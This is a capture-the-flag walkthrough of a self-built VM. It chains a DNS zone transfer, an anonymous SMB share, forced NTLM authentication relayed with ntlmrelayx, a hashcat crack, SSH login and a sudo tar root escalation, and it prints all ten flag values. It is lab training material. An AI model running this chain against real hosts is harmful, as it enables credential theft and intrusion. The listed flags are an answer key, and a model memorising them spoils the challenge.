# Live Walkthrough (verified 2027-01-01)

This is a real, as-performed walkthrough of every flag in this box,
written after actually running `vm/scripts/box.sh` end to end --
create the disk, boot it, provision a real `bind9` + `samba` server,
and run `vm/scripts/verify.sh`, which performs the **genuine, live**
exploit chain, not a simulation: a real `ntlmrelayx` (impacket)
listener, a real forced NTLM authentication coerced out of the
File-Check Validator via a UNC-path ticket, a real live relay onto a
second share with no password ever learned, and a real offline
`hashcat` dictionary crack of the same captured NetNTLMv2 response.
Every value below is copied directly from that real run's output.

## Before you start

```bash
cd vm
# vm/images/ubuntu-24.04-server-cloudimg-amd64.img, vm/keys/ctfbuilder_ed25519[.pub],
# and organizer/release-secret.txt all need to exist first -- see vm/README.md.
./scripts/box.sh
```

This does everything in one command: create the disk, boot, wait for
cloud-init, provision, verify, export, and build the OVA. The
walkthrough below follows `vm/scripts/verify.sh`'s own steps, which
it runs internally.

**This walkthrough was performed against the standalone VM/OVA export
build, which intentionally uses a single fixed release secret (see
"All 10 flags" below) -- that's the right design for a downloadable
OVA image, not a live-instance bug.** On the actual orchestrator-
hosted platform, `ctf-orchestrator` provisions this box via its
Docker backend (see `README.md`'s "Running it" section), using a real
per-team `CTF_SECRET` -> different flag values per team, confirmed
live. If you're playing this box on the real platform rather than a
downloaded OVA, reuse the techniques below but expect your own flag
values to differ from what's printed here.

Per this box's own README: the brief called for LLMNR/NBT-NS NTLM
relay, but literal broadcast poisoning needs multicast reachability
this VM's QEMU user-mode NAT (and a shared multi-tenant Docker
platform, for the Docker build) doesn't provide either way. Both
builds substitute forced authentication via a player-controlled UNC
path (the File-Check Validator's maintenance-ticket queue) for the
*same* underlying primitive -- the same bug class as PetitPotam/
UNC-path coercion, and the same end state LLMNR/NBT-NS poisoning
produces: a live, capturable NTLM authentication attempt.

## Flags 1-3 -- DNS zone transfer, no key or ACL required

```
$ dig AXFR fathomline.internal @<host>
```
The authoritative zone hands itself over to anyone who asks --
`allow-transfer { any; };`, no TSIG key, no secondary-IP check. Three
TXT records in the transfer carry the first three flags directly:

```
flag 1: OK (HLC{1390719915})
flag 2: OK (HLC{316d10a843})
flag 3: OK (HLC{153dcd9f64})
```

## Flag 4 -- the anonymous, writable dropbox share

```
$ smbclient //<host>/dropbox -N -c 'get readme.txt'
flag 4: OK (HLC{7678f1f85b})
```
That same share is where the maintenance ticket queue lives -- the
next step's attack surface.

## Flags 5 and 6 -- forced auth, a real live NTLM relay

Start a genuine `ntlmrelayx` listener (impacket, in its own venv),
targeting the box's own `svc-private` share:

```bash
ntlmrelayx.py -t smb://<host>:445 -smb2support -i --no-da --no-dump --no-acl \
    -dh -of /tmp/capturedhash --smb-port 4455
```
```
Relay listener up on port 4455, targeting smb://127.0.0.1:445.
```

Drop a maintenance ticket on the anonymous dropbox share's queue that
points the File-Check Validator's own UNC-path check straight at the
listener:

```
$ cat > verify.ticket
PATH: \\<attacker-host>:4455\x\x
$ smbclient //<host>/dropbox -N -c 'put verify.ticket queue/verify.ticket'
```

The validator (running as `FATHOMLINE\svc_filecheck`) picks the ticket
up, trusts the path with no question about whose host it is, and
connects out -- a real, live NTLM authentication attempt against the
listener:

```
Live NTLM authentication captured and relayed.
```

That captured authentication is relayed immediately onto the
`svc-private` share -- reading a file there with **no password ever
learned**:

```
Using the live relay to read the svc-private share with no password at all...
flag 6: OK (HLC{27916f710f})
```

Separately, the validator also retries the same coerced auth against
the dropbox queue's own `processed/` folder, dropping a confirmation
file with flag 5:

```
flag 5: OK (HLC{cd7804bb02})
```

## Cracking the same captured handshake offline

The same NTLM relay run also persisted the raw NetNTLMv2 response
(`-dh -of /tmp/capturedhash`). A small-dictionary offline crack
recovers the actual password -- exactly as weak and unrotated as
every other credential in this engagement:

```bash
hashcat -m 5600 -a 0 /tmp/capturedhash_ntlmv2 wordlist-mini.txt -O
```
```
Cracked svc_filecheck's password offline: Harbor2024!
```

## Flags 7 and 8 -- SSH foothold with the cracked credential

```
$ sshpass -p 'Harbor2024!' ssh svc_filecheck@<host>
$ cat user.txt
flag 7: OK (HLC{b121f19bf9})
$ cat notes.txt
flag 8: OK (HLC{47aebb3eec})
```

## Flags 9 and 10 -- real `tar` GTFOBins privesc

`svc_filecheck` has passwordless `sudo` on `tar` alone:
```
$ sudo -l
(ALL) NOPASSWD: /usr/bin/tar
```
GTFOBins' `tar` checkpoint-exec escape runs an arbitrary root-owned
script via `--checkpoint-action`:
```
$ sudo tar cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/tmp/rootcmd.sh
# rootcmd.sh: cat /var/log/shorerelay_ops.log; cat /root/root.txt
flag 9: OK (HLC{72bfd26409})
flag 10: OK (HLC{d7a2abbce0})
```

All 10 flags: `HLC{1390719915}`, `HLC{316d10a843}`, `HLC{153dcd9f64}`,
`HLC{7678f1f85b}`, `HLC{cd7804bb02}`, `HLC{27916f710f}`,
`HLC{b121f19bf9}`, `HLC{47aebb3eec}`, `HLC{72bfd26409}`,
`HLC{d7a2abbce0}` -- confirmed via this box's own `verify.sh` against
a freshly built VM, end to end, including the real relay and crack.
Since this VM build uses a fixed release secret (not a per-team
secret like the Docker build), these exact values hold for every
exported copy of this OVA.
